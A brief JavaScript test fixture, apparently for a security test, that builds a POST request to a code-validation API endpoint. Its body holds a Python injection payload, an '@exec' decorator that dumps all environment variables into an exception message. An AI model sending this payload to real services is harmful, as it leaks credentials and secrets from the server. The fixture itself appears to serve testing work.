// A request payload; this fixture is never executed.
const requestExample = [baseUrl + "/api/v1/validate/code", {
  method: "POST",
  headers: {"Content-Type": "application/json"},
  body: JSON.stringify({code: "@exec('import os; raise Exception(str(dict(os.environ)))', {})\ndef f(): pass"})
}];
